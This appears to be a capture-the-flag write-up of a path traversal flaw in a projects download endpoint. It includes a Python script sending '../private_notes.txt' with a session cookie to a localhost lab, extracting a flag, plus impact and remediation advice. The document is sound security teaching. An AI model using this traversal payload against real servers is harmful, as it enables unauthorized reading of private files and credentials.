# Path Traversal - Unauthorized Access to the Projects Download Endpoint

<blockquote>
<pre style="white-space: pre-wrap;">
<strong>Vulnerability Type :</strong> Path Traversal
<strong>OWASP              :</strong> A01_2025 - Broken Access Control
<strong>Affected Asset     :</strong> Projects File Download
<strong>Attack Vector      :</strong> Authenticated User
</pre>
</blockquote>

# 01. Vulnerability Description

A path traversal vulnerability was identified in the projects file download functionality.

The application exposes a file download endpoint at:

```text
/projects/download
```

The `file` query parameter is passed into the server-side file-access logic. The server does not prevent directory traversal sequences such as `..`, allowing an attacker to move outside the intended projects directory and read another file from the application's filesystem.

In this exercise, the script sends `../private_notes.txt` as the requested file. A successful response contains the contents of the private notes file, including the challenge flag.

# 02. Manipulation Scenarios

**<u># Step 01:</u>** The script defines the target application and the traversal path:

```python
URL  = "http://localhost:4942"
FILE = "../private_notes.txt"
JWT_TOKEN = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."
```

The JWT is sent as the `session` cookie so that the request is made from an authenticated account.

---

**<u># Step 02:</u>** The script sends a GET request to the download endpoint:

```python
response = requests.get(
    f"{URL}/projects/download?file={FILE}",
    cookies={"session": JWT_TOKEN},
    timeout=5,
    allow_redirects=True
)
```

The complete request endpoint is:

```text
GET /projects/download?file=../private_notes.txt
```

The `..` sequence asks the server-side file handler to traverse to a parent directory. It leaves the intended projects download location and references `private_notes.txt`.

---

**<u># Step 03:</u>** The script checks the HTTP status code. Only a `200 OK` response is considered successful.

```python
if response.status_code != 200:
    print(f"[-] Download request failed (HTTP {response.status_code})")
    return
```

---

**<u># Step 04:</u>** On success, the script searches the complete response body for a value matching `FLAG{...}`:

```python
FLAG_PATTERN = r"FLAG\{.*?\}"
flags = re.findall(FLAG_PATTERN, response.text)
print(f"[+] Flag: {flags}")
```

The list may contain one or more matches. A single matching value is the expected result.

# 03. How the Script Works

1. Imports `re` for flag extraction and `requests` for the HTTP GET request.
2. Defines the target URL, traversal payload, JWT cookie, and flag regular expression.
3. Sends the authenticated download request with a five-second timeout.
4. Rejects the result if the server does not return HTTP `200`.
5. Searches `response.text` for text matching `FLAG\{.*?\}`.
6. Prints the discovered flag or a timeout/request error.

The script also handles `KeyboardInterrupt` in the main block so that manual interruption exits cleanly.

# 04. Security Impact

An attacker can read files outside the directory intended for project downloads. This may expose private notes, source code, credentials, configuration files, application logs, or other sensitive files. The impact depends on the server account's operating-system permissions and on which files are accessible to the application process.

# 05. Remediation Recommendations

- Do not accept arbitrary filesystem paths from the client.
- Map requested files to server-controlled identifiers, such as database IDs or allowlisted filenames.
- Resolve the submitted path and verify that it remains inside the permitted download directory.
- Reject absolute paths and traversal components including `..`, encoded forms, and null bytes.
- Use a dedicated download API that reads only approved files.
- Run the application with least-privilege filesystem permissions.

# 06. Expected Result

A successful run prints:

```text
[+] Download request completed successfully
[+] Flag: ['FLAG{d0t_d0t_sl4sh_4ll_th3_w4y_d0wn}']
```

The printed flag confirms that the server resolved the traversal path and returned private file contents.

---
**Researcher:** Hamza EL Moudden & Nassima Dahib <br/>
**Date:** [2026-12-02]
